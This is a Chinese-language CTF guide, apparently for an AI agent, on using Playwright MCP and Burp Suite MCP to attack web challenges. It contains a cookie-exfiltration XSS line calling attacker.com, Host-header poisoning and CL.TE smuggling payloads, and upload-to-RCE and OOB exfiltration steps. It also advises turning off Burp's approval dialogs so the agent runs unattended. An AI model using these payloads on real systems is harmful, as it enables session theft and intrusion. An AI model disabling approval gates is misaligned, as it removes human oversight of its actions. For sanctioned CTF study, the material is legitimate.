# CTF Web - MCP 服务器集成

对于 Web 挑战，有两个 MCP 服务器很重要，它们从相反的两侧发起攻击：

- **Playwright MCP** 从 agent 驱动真实浏览器（Chromium/Firefox/WebKit）——适用于 *浏览器* 本身是漏洞一部分的 bug（DOM XSS、admin-bot 模拟、SPA 客户端密钥、多步认证流程）。
- **Burp Suite MCP** 将运行中的 Burp 暴露给 agent——适用于 *线上* 层面（头部级别的 HTTP/1.1 和 HTTP/2 控制、请求走私、通过 Collaborator 的带外回调、挖掘代理中已捕获的流量）。

它们可以配对使用，而配对只需要一个标志：用 `--proxy-server http://127.0.0.1:8080 --ignore-https-errors` 启动 Playwright MCP，在该浏览器中浏览应用，然后挖掘 Burp 的代理历史，找出 JavaScript 调用过的 API 面。如果不加代理标志，两个服务器永远不会看到对方的流量。

## 目录
- [Playwright MCP（浏览器自动化）](#playwright-mcp-browser-automation)
  - [安装配置](#setup)
  - [核心工具](#core-tools)
  - [复现 Admin Bot（DOM XSS）](#reproducing-the-admin-bot-dom-xss)
  - [DOM、Console 与网络检查](#dom-console--network-inspection)
  - [认证流程与文件上传](#authenticated-flows--file-upload)
  - [何时使用 Playwright MCP 而非 curl](#when-to-use-playwright-mcp-vs-curl)
- [Burp Suite MCP（线级利用）](#burp-suite-mcp-wire-level-exploitation)
  - [安装配置](#setup-1)
  - [先解除 Agent 的阻塞（审批门禁）](#unblock-the-agent-first-approval-gates)
  - [核心工具（完整签名）](#core-tools-full-signatures)
  - [目标三元组：Host 头解耦](#the-target-triple-host-header-decoupling)
  - [原始请求：HTTP/1.1 与线上存活内容](#raw-requests-http11--what-survives-the-wire)
  - [HTTP/2：基于 Map 及其限制](#http2-map-based-and-its-limits)
  - [Repeater 与 Intruder：仅暂存，无结果](#repeater--intruder-staging-only-no-results)
  - [挖掘代理历史](#mining-proxy-history)
  - [Collaborator：盲 SSRF / XXE / OOB](#collaborator-blind-ssrf--xxe--oob)
  - [Scanner、编码与实用工具](#scanner-encoding--utilities)
  - [快速路径：从零到 flag](#fast-path-zero-to-flag)
- [何时使用 Burp MCP vs curl vs Playwright MCP](#when-to-use-burp-mcp-vs-curl-vs-playwright-mcp)

若要与 CTF *平台* 本身交互（读取挑战、下载附件、提交 flag），请参见
[../solve-challenge/SKILL.md](../solve-challenge/SKILL.md#ctf-platform-interaction-via-playwright-mcp)。

---

## Playwright MCP（浏览器自动化）

许多 Web 挑战需要 *真实浏览器*：只有在 JS 运行后才触发的 DOM XSS、admin-bot 模拟、客户端加密、SPA 状态，或登录后的多步流程。**Playwright MCP** 使用结构化的无障碍快照（无需截图/视觉）从 agent 驱动真实的 Chromium/Firefox/WebKit 浏览器，因此 agent 可以导航、点击、输入、检查 DOM、读取 console 并观察网络流量。

### 安装配置

仓库：`https://github.com/microsoft/playwright-mcp`（Apache-2.0，微软官方，已测试 v0.0.78+）。

```bash
# Launch the MCP server (Node.js required); most clients auto-manage this:
npx @playwright/mcp@latest
# Headed browser for admin-bot-style challenges that need a visible page:
npx @playwright/mcp@latest --headless=false
# The browser binary is a SEPARATE download — without it every tool call errors
# with 'Browser "chrome-for-testing" is not installed':
npx @playwright/mcp@latest install-browser chrome-for-testing
```

### 核心工具

- 导航：`browser_navigate`、`browser_navigate_back`、`browser_tabs`
- 读取状态：`browser_snapshot`（无障碍树——主要的“看页面”工具；`depth` 用于裁剪，`target` 用于限定范围，`filename` 用于卸载），`browser_find`（**在**快照上做正则/文本搜索——当你只需要一个元素或一个值时便宜得多），`browser_take_screenshot`、`browser_console_messages`、`browser_network_requests` → `browser_network_request`
- 交互：`browser_click`、`browser_type`、`browser_fill_form`、`browser_press_key`、`browser_select_option`、`browser_hover`、`browser_drag`、`browser_drop`、`browser_file_upload`、`browser_handle_dialog`、`browser_resize`
- 脚本：`browser_evaluate`（页面上下文中的 JS；`filename` 用于卸载大块转储），`browser_wait_for`、`browser_run_code_unsafe`（针对 `page` 对象的任意 Playwright 代码——`page.route` 拦截、多页面流程、原始 `page.request`；等效于 RCE，因此仅当结构化工具无法表达该步骤时才使用）

**网络请求需要两个工具，而不是一个。** `browser_network_requests` *只* 返回一个带编号的 `[METHOD] url => [status]` 列表——**没有头部也没有响应体**。token、session ID 和 flag 都在响应体里，你必须按请求逐个获取：

```text
browser_network_requests static=false filter="/api/"   # narrow the list first
browser_network_request index=2 part="response-body"   # ← the actual payload
# part = request-headers | request-body | response-headers | response-body
```

已端到端验证：一个 `fetch('/api/token')` 返回 `{"status":"ok","token":"flag{...}"}`，它在 `browser_network_requests` 中只显示为 `[GET] /api/token => [200] OK`；只有 `browser_network_request part="response-body"` 才会给出 flag。

**会隐藏证据的默认值：**

- `browser_network_requests` 需要显式指定 `static`；`static=false` 会省略图片/字体/脚本（通常正是你想要的，但要明确指定）。
- `browser_console_messages` 默认 `all=false` —— **仅包含上次导航以来的消息**。初始页面加载期间记录的 flag 在你再次导航后就会消失。查找时请传入 `all=true`。`level` 默认为 `info`（每个级别都包含更严重的级别）。

**产物会写入磁盘，位于你的工作目录中。** 快照、console 日志以及服务器未以纯文本发送的任何响应体都会写入进程 CWD 下的 `.playwright-mcp/`，并以 *路径* 而非内联内容的形式返回给你——请读取文件查看。将 `.playwright-mcp/` 加入 `.gitignore`，以免浏览器驱动的挑战被提交。

**关键洞察：** `browser_snapshot` 返回带有稳定元素引用的结构化无障碍树——在决定点击/输入什么时优先使用它而非截图。当你已经知道要找什么时，`browser_find` 优于完整快照：它只返回匹配的节点及上下文，token 消耗只有一小部分。

### 复现 Admin Bot（DOM XSS）

许多 XSS 挑战都有一个“admin bot”，它会带着 cookie 中的 flag 访问你的 URL。当没有提供 bot（或在本地测试）时，Playwright MCP *就是* 你的 bot：以脚本化受害者的身份导航到 payload URL 并观察结果。

```text
browser_navigate "https://chall.example.com/?q=<img src=x onerror=...>"
browser_console_messages        # did the payload execute? read console output
browser_network_requests        # did it exfil to your listener?
```

要端到端验证窃取 cookie 的 payload，设置一个测试 flag cookie，并确认数据外带到你控制的占位收集器：

```javascript
// browser_evaluate — simulate the victim holding the flag, then verify exfil
// Real challenge cookie is HttpOnly; this only models the non-HttpOnly case.
document.cookie = "flag=flag{test}; path=/";
new Image().src = "https://attacker.com/c?" + document.cookie;
```

**关键洞察：** Playwright MCP 让 agent *成为* admin bot——它像受害者浏览器一样运行页面的 JavaScript，因此纯 DOM XSS、框架 gadget（Angular/Vue sandbox escape）以及从未出现在原始 HTML 中的 mutation-XSS 都变得可观测。可配合 [client-side.md](client-side.md) 和 [client-side-advanced.md](client-side-advanced.md) 中的 payload 使用。

### DOM、Console 与网络检查

```text
browser_navigate "https://chall.example.com/app"
browser_find text="flag"        # cheapest first pass over the rendered page
browser_snapshot depth=6        # accessibility tree: hidden inputs, roles, refs
browser_evaluate "() => window.__APP_STATE__"   # dump SPA state / client secrets
browser_evaluate "() => [...document.scripts].map(s => s.src)"  # enumerate JS bundles
browser_network_requests static=false           # discover the endpoints...
browser_network_request index=<n> part="response-body"   # ...then read the payload
browser_console_messages level="info" all=true  # source maps, debug leaks, stack traces
```

客户端挑战经常把答案藏在 JS 中：客户端 HMAC secret、被禁用的按钮、在内存中拼装出的 flag。`browser_evaluate` 可以读取从未出现在所提供 HTML 中的实时 JS 值——已验证：仅存在于 `window.__APP_STATE__` 中的 secret 可以通过一次调用取回。

**关键洞察：** 网络工具对（network pair）能揭示真正的 API 面（XHR/fetch 端点、bearer token、WebSocket URL），而静态 `curl` HTML 会错过这些，因为 JavaScript 是在加载后才发出请求的——但发现和取 payload 是**两次独立的调用**。列出请求只能告诉你端点存在；只有 `browser_network_request part="response-body"` 才能告诉你它返回了什么。停在列表这一步是错过 flag 的最常见方式。

### 认证流程与文件上传

```text
browser_navigate "https://chall.example.com/login"
browser_fill_form               # username/password fields (refs from snapshot)
browser_click <login button ref>
browser_wait_for "Dashboard"    # wait for post-login state
# session cookies now persist in the browser context for subsequent requests
browser_file_upload "/tmp/shell.png"   # drive an upload-to-RCE flow in-browser
```

**关键洞察：** Playwright 在多次工具调用之间保留浏览器上下文（cookie、localStorage），因此多步认证挑战——登录、导航到受保护功能、触发 bug——无需手动重发会话头部即可工作。这是 [auth-and-access.md](auth-and-access.md) 中头部/cookie 伪造的浏览器侧补充。

### 何时使用 Playwright MCP 而非 curl

| 情况 | 使用 |
|-----------|-----|
| Bug 需要 JavaScript 执行（DOM XSS、SPA、客户端加密） | Playwright MCP |
| 模拟 admin bot / 受害者浏览器 | Playwright MCP |
| 读取 JS 发起的 API 调用、实时 DOM 或客户端密钥 | Playwright MCP |
| 多步认证 UI 流程 | Playwright MCP |
| 原始请求走私、头部注入、字节级 payload | Burp MCP（下文）/ `curl` |
| 捕获所有流量以便后续用正则挖掘 | Playwright MCP **经由** Burp（`--proxy-server`） |
| 快速模糊测试 / 暴力破解 | `ffuf` / `requests` —— 更快，无浏览器开销 |

**关键洞察：** 当 *浏览器* 本身是漏洞的一部分（客户端执行、受害者模拟）时选择 Playwright MCP。对于需要精确控制线上字节的服务端 bug，下文的 Burp MCP 章节（或 `curl`/`requests`）才是正确的工具——浏览器会以破坏走私和注入 payload 的方式对请求进行规范化和重新编码。

---

## Burp Suite MCP（线级利用）

有些 Web 挑战是赢在线上层面的：字节精确的请求、HTTP/2 走私、用于盲 SSRF/XXE 的带外（OOB）回调，或带着一个变异字节重放请求上千次。**Burp Suite 官方 MCP Server**（[PortSwigger/mcp-server](https://github.com/PortSwigger/mcp-server)）将运行中的 Burp Suite（Community 或 Pro）暴露给 agent：通过 Burp 的引擎发送原始 HTTP/1.1 和 HTTP/2 请求、驱动 Repeater 和 Intruder、挖掘浏览器驱动应用时捕获的代理历史，并从 Burp Collaborator 获取 OOB 交互数据——全程无需离开 agent 循环。

Burp MCP 是上文 Playwright 的 *浏览器级* 自动化的 *线级* 补充。两者配合良好：在通过 Burp 代理的 Playwright 浏览器中浏览应用，然后挖掘 `get_proxy_http_history`，找出 JS 调用过的 API 面。

### 安装配置

仓库：`https://github.com/PortSwigger/mcp-server`（PortSwigger 官方，以 Burp 扩展 jar 分发；BApp Store 上也有，名称为 "MCP Server"）。

Burp Pro/Community 必须在加载扩展的情况下运行——MCP 服务器位于 Burp *内部*，因此**在 Burp 启动之前什么都无法工作**。如果 agent 在 Burp 未运行时启动，客户端会将服务器标记为失败，`mcp__burp__*` 工具永远不会出现；请先启动 Burp，然后再启动（或重启）agent。

```bash
# 1. Build the extension jar (needs JDK 17+; the proxy jar ships in libs/):
git clone https://github.com/PortSwigger/mcp-server.git
cd mcp-server && ./gradlew embedProxyJar    # -> build/libs/burp-mcp-all.jar

# 2. Launch Burp Suite, then load the jar:
#    Extensions -> Installed -> Add -> Type: Java -> select burp-mcp-all.jar
#    An "MCP" tab appears; confirm the server is Enabled (default 127.0.0.1:9876).
#    Tick 'Automatically reload extensions on startup' so it survives restarts.

# 3. Register with the agent. The SSE endpoint is the BASE URL (root path),
#    NOT /sse — GET /sse returns 404 on current builds:
claude mcp add --transport sse burp http://127.0.0.1:9876
```

只支持 stdio 的客户端可以使用捆绑的代理代替 SSE：

```bash
java -jar /path/to/mcp-proxy-all.jar --sse-url http://127.0.0.1:9876
```

不借助 agent 进行验证——握手就是普通的 SSE + JSON-RPC：

```bash
curl -s -i http://127.0.0.1:9876/sse | head -1   # HTTP/1.1 404 Not Found  <- wrong path
curl -sN http://127.0.0.1:9876/       | head -2   # event: endpoint
                                                  # data: ?sessionId=<uuid>
# then POST {"jsonrpc":"2.0","id":1,"method":"tools/list"} to /?sessionId=<uuid>
```

**关键洞察：** 文档中给出的 `http://127.0.0.1:9876/sse` 路径在当前构建中会返回 404——SSE 流由基础 URL `/` 提供。如果客户端报告 "failed to connect"，在调试其他任何东西之前先去掉 `/sse` 后缀。

### 先解除 Agent 的阻塞（审批门禁）

**这正是有用的 Burp MCP 与卡死的 agent 之间的区别。** 默认情况下 `requireHttpRequestApproval` 和 `requireDataAccessApproval` 都处于**开启**状态，因此第一次调用 `send_http1_request` 或 `get_proxy_http_history` 会在 Burp *内部* 弹出一个模态 Swing 对话框，工具调用会一直阻塞到有人点击。已验证：该调用并非只是返回得慢——JSON-RPC POST 本身永远得不到响应，Burp EDT 被阻塞，所有其他涉及 UI 的工具都会排在它后面挂起。无人值守的 agent 会在第一次请求时就卡住。

在开始工作之前，在 Burp 的 **MCP** 标签页中：

| 设置 | 默认值 | CTF 中设置为 | 原因 |
|---------|---------|-------------|-----|
| `Require approval for HTTP requests` | on | **off**（或添加自动批准目标） | 否则每个新主机都会阻塞在对话框上 |
| `Require approval for project data access` | on | **off**（或勾选全部三个 `Always allow …`） | 门控 HTTP 历史、WebSocket 历史、Organizer |
| `Enable tools that can edit your config` | **off** | 如果需要 `set_user_options` 则开启 | 否则这些工具只会返回拒绝字符串 |

当你在盯屏时保持审批开启也没问题：对话框提供 `Allow Once` / `Always Allow Host` / `Always Allow Host:Port` / `Deny`，其中“always”选项会追加到自动批准列表。自动批准条目接受 `host`、`host:port` 和 `*.domain` 通配符，因此 `*.ctf.example.com` 一条记录就能为整场比赛放行。

关闭配置编辑后，`set_user_options` / `set_project_options` 会返回：
`User has disabled configuration editing. They can enable it in the MCP tab…`
——已在实际运行中验证，很容易误认为是 bug。

**关键洞察：** MCP 设置位于扩展的**项目**数据中，而非用户偏好设置——临时项目每次启动都会重置所有复选框。为比赛打开一个*已保存*的项目文件，勾选一次，agent 就能在剩余赛事期间无人值守运行。

### 核心工具（完整签名）

27 个工具，全部以 `mcp__burp__` 为前缀（已针对服务器 `burp-suite` v1.1.2 验证）。**必需参数没有默认值**——省略 `count`/`offset` 会直接失败并报 `Fields [count, offset] are required…`，每个发送请求的工具都需要完整的目标三元组：

```text
send_http1_request(content, targetHostname, targetPort, usesHttps)
send_http2_request(pseudoHeaders, headers, requestBody, targetHostname, targetPort, usesHttps)
create_repeater_tab(content, targetHostname, targetPort, usesHttps, tabName?)
create_repeater_tab_http2(pseudoHeaders, headers, requestBody, targetHostname, targetPort, usesHttps, tabName?)
send_to_intruder(content, targetHostname, targetPort, usesHttps, tabName?)

get_proxy_http_history(count, offset)
get_proxy_http_history_regex(regex, count, offset)
get_proxy_websocket_history(count, offset)
get_proxy_websocket_history_regex(regex, count, offset)
get_organizer_items(count, offset)
get_organizer_items_regex(regex, count, offset)
get_scanner_issues(count, offset)                    # Pro only

generate_collaborator_payload(customData?)           # Pro only
get_collaborator_interactions(payloadId?)            # Pro only

url_encode(content)      url_decode(content)
base64_encode(content)   base64_decode(content)
generate_random_string(length, characterSet)

output_user_options()    output_project_options()
set_user_options(json)   set_project_options(json)    # gated, see above
set_proxy_intercept_state(intercepting)
set_task_execution_engine_state(running)
get_active_editor_contents()  set_active_editor_contents(text)
```

**Community 版没有 Collaborator，也没有 scanner。** 那三个工具仅在版本为 `PROFESSIONAL` 时注册——在 Community 上它们完全不会出现在 `tools/list` 中，因此围绕 Collaborator 构建的盲 SSRF 方案需要在开始之前准备替代监听器（`interactsh`，或你自己的 DNS/HTTP 盒子）。

分页工具会返回字面字符串 `Reached end of items`，条件是 `offset` 超过最后一个元素——循环终止的条件是这个哨兵值，而不是空结果。每个条目都是 JSON，且**单个条目在 5000 个字符处被截断**，并追加 `... (truncated)`。深埋在大型响应体中的 flag 会被截掉：使用 `_regex` 变体缩小范围，或使用 `send_http1_request` 重新发送请求以获取未截断的响应。

### 目标三元组：Host 头解耦

`targetHostname` / `targetPort` / `usesHttps` 决定 **TCP 连接发往何处**。不会从 `content` 中解析任何 URL，因此请求内部的 `Host:` 头与 socket 目标完全独立。这种解耦对整个 bug 家族来说是一个免费的原语——而且在这里比用 `curl` *更容易*，后者需要 `--resolve` 技巧：

```text
# Host header injection / password-reset poisoning / cache poisoning:
targetHostname=chall.example.com  targetPort=443  usesHttps=true
content:  GET /reset HTTP/1.1
          Host: attacker.example.net

# Virtual-host brute force against an IP, hunting an internal vhost:
targetHostname=10.0.0.5  targetPort=80  usesHttps=false
content:  GET / HTTP/1.1
          Host: admin.internal
```

**关键洞察：** 这个三元组也是陷阱。`usesHttps=true` 搭配 `targetPort=80`（或反之）会在 TLS 层失败并给出令人困惑的错误，而从先前请求复制的过期 `Host` 会静默把你路由到错误的 vhost。当响应看起来不合理时，先检查三元组，再怀疑 payload。

### 原始请求：HTTP/1.1 与线上存活内容

`send_http1_request` 比 `curl` 更接近线上层面——但它**并非字节精确**，准确了解它在何处重写请求，决定了走私挑战能否通过 MCP 解决。

扩展对每个请求运行 `normalizeHttpContent`。它在第一个空行处分割，并以不同方式处理两半：

| 区域 | 处理方式 |
|--------|-----------|
| **Prelude**（请求行 + 头部） | 重写：字面 `\r\n` → 真实 CRLF，字面 `\n` → CRLF，**裸 LF → CRLF**，**游离 CR 被剥离** |
| **Body**（第一个空行之后） | **原样保留**——真实 LF、字面 `\n` 和二进制字节都原封不动通过 |

这个重写存在的原因是 MCP 客户端在 JSON 字符串参数中经常输出四个字符 `\`,`r`,`\`,`n` 而非真正的 CR+LF，严格的服务器会以 `400` 拒绝。这是一个易用性修复，代价是你失去了对头部的字节级控制：

| 走私 / 注入技巧 | 能通过 `send_http1_request` 吗？ |
|------------------------------|-------------------------------|
| 块大小游戏、终止 `0\r\n\r\n`、被走私的请求本身（全部在 **body** 中） | **是**——body 原样保留 |
| 重复的 `Content-Length` / `Transfer-Encoding` 头 | **是** |
| Obs-fold 续行（`\r\n\tchunked`） | **是**——tab/空格保留，CRLF 会被重新插入 |
| 空格/tab 技巧（`Transfer-Encoding : chunked`、尾随空格） | **是** |
| 头部值中的垂直 tab / 换页符 / NUL | **是**——只有 CR 和 LF 会被改动 |
| **裸 LF 头部终止符**（`Transfer-Encoding: chunked\nX: y`） | **否**——被规范化为 CRLF |
| **仅 CR 终止符**、`\r\rX:`、孤立 CR 去同步 | **否**——CR 被剥离且*不*产生换行，导致两个头部**合并为一个损坏的值** |
| 省略最后的空行以阻塞解析器 | **不可靠**——`normalizeHttpContent` 会保留它的缺失（整个输入被当作 prelude），但 Burp 的请求构建器在序列化时可能补上终止符 |

```text
send_http1_request
  targetHostname=chall.example.com  targetPort=443  usesHttps=true
  content:
    POST /login HTTP/1.1
    Host: chall.example.com
    Content-Type: application/x-www-form-urlencoded
    Content-Length: 34
    Transfer-Encoding: chunked

    0

    GET /admin HTTP/1.1
    X-Ignore: X
```

通过捕获另一端的原始 socket 确认了两个行为，两者都是走私流程所依赖的：

- **`Content-Length` 永远不会被重新计算。** `Content-Length: 999` 搭配 5 字节 body 到达时仍是 `Content-Length: 999` + `AAAAA`。蓄意的长度/body 不匹配——CL 去同步的全部基础——会原封不动通过。
- **头部顺序和大小写会被保留。** `X-Case-SeNsItIvE` 到达时大小写不变，重复的 `Content-Length: 5` / `Content-Length: 6` 都按给定顺序到达。

**关键洞察：** 经典的 CL.TE / TE.CL 去同步可以正常工作，因为技巧位于 **body** 中，而且长度不会替你修正。*不能*工作的，是任何依赖裸 LF 或孤立 CR 作为**头部**终止符的去同步——这一整类都会被规范化掉，而孤立 CR 的情况会*通过合并头部静默失败*（`Transfer-Encoding: chunked\rX-Smuggled: yes` 发出后变成 `Transfer-Encoding: chunkedX-Smuggled: yes`），所以你得到的是 200 且没有去同步，而不是错误。当某个头部级技巧表现得像是消失了，那它确实消失了：这类情况请降级到原始 socket（`socket`/`openssl s_client`/`pwntools`），其他情况继续使用 Burp MCP。

### HTTP/2：基于 Map 及其限制

`send_http2_request` **不是**原始字节工具。它接受两个 JSON 对象和一个 body，并为你构建帧：

```text
send_http2_request
  targetHostname=chall.example.com  targetPort=443  usesHttps=true
  pseudoHeaders: {"method":"POST","path":"/admin","scheme":"https","authority":"chall.example.com"}
  headers:       {"content-type":"application/json"}
  requestBody:   {"id":1}
```

伪头部会自动加上 `:` 前缀（传 `method` 或 `:method` 都可以）并按 `:scheme, :method, :path, :authority` 的顺序发出；你添加的任何额外 key 会追加在后面，这正是**伪头部注入**得以实现的原因。但由于两个参数都是 key 小写的 map，有两件事不可能做到：

- **重复头部**——JSON 对象不能容纳两个 `content-length`，因此 H2 重复头部去同步不可行
- **大写头部名称**——在组帧前 key 会被转为小写，这杀死了依赖大小写保留到后端的 H2 降级技巧

**关键洞察：** 使用 `send_http2_request` 进行 H2.CL/H2.TE 走私（把冲突的 `content-length`/`transfer-encoding` 放入 `headers`，被走私的请求放入 `requestBody`），以及头部值内 CRLF 和伪头部注入——这些是*可以*做到的，而 `curl` 无法表达。对于重复或区分大小写的 H2 头部，你需要原始 H2 客户端（`h2spec`、`hyper-h2`、Burp 自带的 HTTP/2 模式 Repeater 配合 inspector 编辑）。

### Repeater 与 Intruder：仅暂存，无结果

在围绕 Intruder 规划任何暴力破解之前先读这段：**`send_to_intruder` 和 `create_repeater_tab` 只*暂存*一个请求。** 它们返回 `Executed tool`，仅此而已。**没有 MCP 工具可以启动 Intruder 攻击、设置 payload 位置或读取攻击结果**，也没有工具可以读取 Repeater 响应。必须由人在 Burp UI 中点击，才会发生任何事情。

```text
create_repeater_tab       # parks a request in a tab for a HUMAN to iterate on
send_to_intruder          # parks a request in Intruder for a HUMAN to configure
```

因此对于自动化模糊测试，agent 实际上只有两个选择：

```bash
# 1. Loop send_http1_request yourself — full response text comes back every call,
#    so grep-extract in the agent loop. Best when each probe needs wire control.
# 2. Shell out to ffuf/requests — far faster for wordlist work:
ffuf -u https://chall.example.com/FUZZ -w wordlist.txt -mc 200,302 -t 40
```

**关键洞察：** 早先“Burp 的引擎替你处理并发和 grep 匹配提取”这一假设在 MCP 上并不成立——那是 Intruder *GUI* 的特性，不是 MCP 接口的特性。将 `send_to_intruder` 视为移交给人类操作员（当你希望他们接手一个很有希望的请求时很有用），并用 `ffuf` 或 `send_http1_request` 循环来驱动自动化模糊测试。

### 挖掘代理历史

所有经过 Burp **代理** 的内容都是可查询的——而“代理”这个词是关键字。你用 `send_http1_request` 发送的请求经过的是 Burp 的 HTTP 引擎，*不是*代理监听器，因此**它们永远不会出现在代理历史中**——已验证：七次 `send_http1_request` 调用之后历史仍返回 `Reached end of items`，而一次 `curl -x http://127.0.0.1:8080` 立即出现。历史的丰富程度只取决于浏览器或客户端先实际推过 8080 端口的流量。在挖掘之前先把流量引进来：

```bash
# Playwright MCP through Burp's proxy — this is the pairing that makes both useful:
npx @playwright/mcp@latest --proxy-server http://127.0.0.1:8080 --ignore-https-errors
# Anything else: point it at the proxy the usual way
curl -x http://127.0.0.1:8080 -k https://chall.example.com/
export HTTP_PROXY=http://127.0.0.1:8080 HTTPS_PROXY=http://127.0.0.1:8080
```

`--ignore-https-errors` 很重要：如果不安装 Burp 的 CA 证书，每次 HTTPS 导航都会因证书错误而失败，历史会保持为空。

然后开始挖掘——记住 `count` 和 `offset` 是**必填**的：

```text
get_proxy_http_history         count=50 offset=0     # walk the whole history
get_proxy_http_history_regex   count=20 offset=0 regex="Authorization: Bearer [\w.-]+"
get_proxy_http_history_regex   count=20 offset=0 regex="/api/v[0-9]+/[a-z]+"
get_proxy_http_history_regex   count=20 offset=0 regex="flag\{|secret|api[_-]?key"
get_proxy_websocket_history_regex count=50 offset=0 regex="flag|secret|token"
```

每个条目返回为 `{"request":"…","response":"…","notes":"…"}`，两个字符串中包含完整的原始头部和 body。正则是 **Java `Pattern`**，针对整个序列化条目进行匹配，因此一个模式可以同时扫过头部、body 和 URL——已验证：对捕获流量使用 `(?i)flag\{` 会返回 *响应体* 中包含 flag 的条目。
Java 正则意味着 `\w`、`(?i)` 和 lookahead 都可用；但它*不*意味着支持 PCRE 递归。用 `offset += count` 分页，直到得到 `Reached end of items`，并记住每个条目在 5000 个字符处被截断。

**关键洞察：** 正则变体把 Burp 的历史变成了可搜索的语料库——无需重新发送任何一个请求，就能拉取应用发出的每个 bearer token、session cookie、隐藏 API 路径、CSRF token 或 source-map URL。这是 `browser_network_requests` 在线级层面的对应物，而且严格更好：一次调用即可 grep 所有流量中的请求*和*响应体，而 Playwright 每个端点需要一次 `browser_network_request` 调用，且只能看到该页面发出的内容。对任何已捕获的会话，把 `(?i)flag\{` 作为第一个调用——这是可用的最便宜 flag 检查。

### Collaborator：盲 SSRF / XXE / OOB

盲打和带外 bug（没有反射响应的 SSRF、盲 XXE、通过 DNS/HTTP 外带的盲 SQLi、反序列化回调）需要一个你控制的监听器。Burp Collaborator 就是这样的监听器，agent 可以端到端驱动它：

**仅 Pro 版**——这两个工具在 Community 上完全不注册。

```text
generate_collaborator_payload
# -> Payload: <31-char-subdomain>.oastify.com     (unique per call)
#    Payload ID: <31-char-subdomain>
#    Collaborator server: oastify.com

# inject the payload into the target (SSRF url=, XXE SYSTEM, DNS exfil, etc.)
send_http1_request ... http://<31-char-subdomain>.oastify.com/x ...

get_collaborator_interactions                    # all interactions
get_collaborator_interactions payloadId="<31-char-subdomain>"
# -> "No interactions detected"  or JSON per hit (type, timestamp, client IP, protocol data)
```

工具列表几乎没有提示的两个参数，都值得使用：

- **`payloadId`** 将交互过滤到单个 payload。为每个注入点生成*独立的* payload，然后轮询各个 ID——命中结果会告诉你**哪个**参数存在漏洞，无需第二轮测试。不做过滤的话你会得到所有交互，必须手动关联。
- **`customData`** 把一个标签烘焙进 payload 子域名，因此回调本身就能识别注入点。**硬限制：≤16 个字母数字字符**——已验证，`"sqli-param-id"` 因连字符被拒绝，报错 `Length of custom data must not exceed 16 alphanumeric characters`。使用简短的字母数字标签，如 `xxe1`、`hdr2`、`ssrfurl`。

Collaborator 捕获 **DNS、HTTP 和 SMTP**。DNS 通道是重要的一环：即使所有出站 HTTP 都被阻止，它也能触发；只要 Java/PHP 目标*解析*了你的主机名，就已经证明了 SSRF。`No interactions detected` 在前几秒是正常的——在判定 payload 失效之前请再次轮询。

**关键洞察：** `get_collaborator_interactions` 为没有带内信号的 bug 闭环——如果 DNS 查询或 HTTP 回调到达，漏洞即被确认，而且交互的子域名/路径/body 往往携带外带数据（主机名、文件内容、逐字符的查询结果）。每个注入点一个 payload 加上 `payloadId` 轮询，可以在一次处理中把“有东西存在漏洞”变成“*这个参数*存在漏洞”。可配合 [server-side.md](server-side.md) 和 [server-side-2.md](server-side-2.md) 中的 SSRF 和 XXE 笔记使用。在 Community 上，改用 `interactsh-client` 或你自己的 DNS/HTTP 监听器。

### Scanner、编码与实用工具

```text
get_scanner_issues count=20 offset=0     # Pro: READ issues that already exist
url_encode / url_decode                  # Burp's own encoders, no shelling out
base64_encode / base64_decode            # unwrap tokens, cookies, JWT segments
generate_random_string                   # cache-buster / unique marker values
```

`get_scanner_issues` 是**只读的，且没有 MCP 工具可以启动扫描。** 在全新项目上它会返回 `Reached end of items`。实际出现的只有 Burp 对已经过代理的流量的*被动*发现，因此只有在你通过 8080 端口浏览过应用之后才有用——而主动扫描仍然需要人工右键 → Scan。

`generate_random_string(length, characterSet)` —— **`characterSet` 是字面字母表，而不是枚举名称。** 已验证：`characterSet="HEX"` 返回 `XHHEHXXXEEXEHHHXXHEX`（抽取自字母 H、E、X），而不是十六进制数字。传入实际字符：`"0123456789abcdef"` → `f47a80c30a807ee9cdd6`。

值得**在会话开始时防御性地调用** `set_proxy_intercept_state(intercepting=false)`：如果 intercept 被留在开启状态，每个经代理的请求都会卡在 Intercept 标签页中，Playwright 和应用看起来都会挂起。`set_task_execution_engine_state(running=false)` 会暂停 Burp 的后台任务——当你手动操作时，可用来阻止爬虫/扫描流量触碰脆弱或有限速的挑战。

**关键洞察：** 编码/解码辅助函数让 JWT、cookie 和 payload 变换留在 agent 循环内，但不要夸大 scanner 的能力——在 MCP 上它只是一个被动发现读取器，而不是一个“指向目标”的按钮。真正的研判来自代理历史正则挖掘加上有针对性的 `send_http1_request` 探测。

### 快速路径：从零到 flag

安排调用顺序，使每一步要么直接得到 flag，要么缩小攻击面：

```text
1. set_proxy_intercept_state intercepting=false        # clear a stale intercept
2. Browse the app through Burp (Playwright MCP with --proxy-server, or curl -x)
3. get_proxy_http_history_regex regex="(?i)flag\{"     # free win check
4. get_proxy_http_history_regex regex="(?i)set-cookie|authorization|api[_-]?key|csrf"
5. get_proxy_http_history_regex regex="/api/|\.js(\?|$)|graphql"   # map the surface
6. send_http1_request on the interesting endpoints — payloads, auth bypass, IDOR
7. Blind/no-reflection bug? generate_collaborator_payload per injection point,
   inject, then get_collaborator_interactions payloadId=<id>
8. Need volume? ffuf or a send_http1_request loop — NOT send_to_intruder
```

**关键洞察：** 步骤 3–5 是三个廉价调用，它们读取的是*你已经拥有的流量*，常常直接给你 flag、session cookie，或挑战所依赖的那个唯一未文档化端点——在编写任何一个 payload 之前先做这些。昂贵且有创造性的工作（步骤 6 起）只应在历史已经映射出的攻击面上运行。

---

## 何时使用 Burp MCP vs curl vs Playwright MCP

| 情况 | 使用 |
|-----------|-----|
| CL.TE/TE.CL 走私、obs-fold/重复头部、chunk 游戏 | Burp MCP（`send_http1_request`） |
| Host 头注入 / vhost 爆破（socket ≠ `Host:`） | Burp MCP（目标三元组） |
| H2.CL/H2.TE 走私、伪头部或值内 CRLF 注入 | Burp MCP（`send_http2_request`） |
| 需要回调监听器的盲/OOB bug（SSRF、XXE、DNS 外带） | Burp MCP Collaborator（**仅 Pro**） |
| 从已捕获流量中挖掘 token/端点 | Burp MCP（代理历史正则） |
| **裸 LF / 孤立 CR 头部去同步** | 原始 socket / `pwntools`——被 MCP 规范化掉 |
| **重复或大写的 HTTP/2 头部** | 原始 H2 客户端——map 无法表达 |
| Bug 需要 JavaScript 执行（DOM XSS、SPA、客户端加密） | Playwright MCP |
| 模拟 admin bot / 受害者浏览器 | Playwright MCP |
| 字典模糊测试、暴力破解、高请求量 | `ffuf` / `requests` —— **不是** `send_to_intruder` |
| 快速一次性请求、脚本化、紧凑的 CI 循环 | `curl` / `requests` |

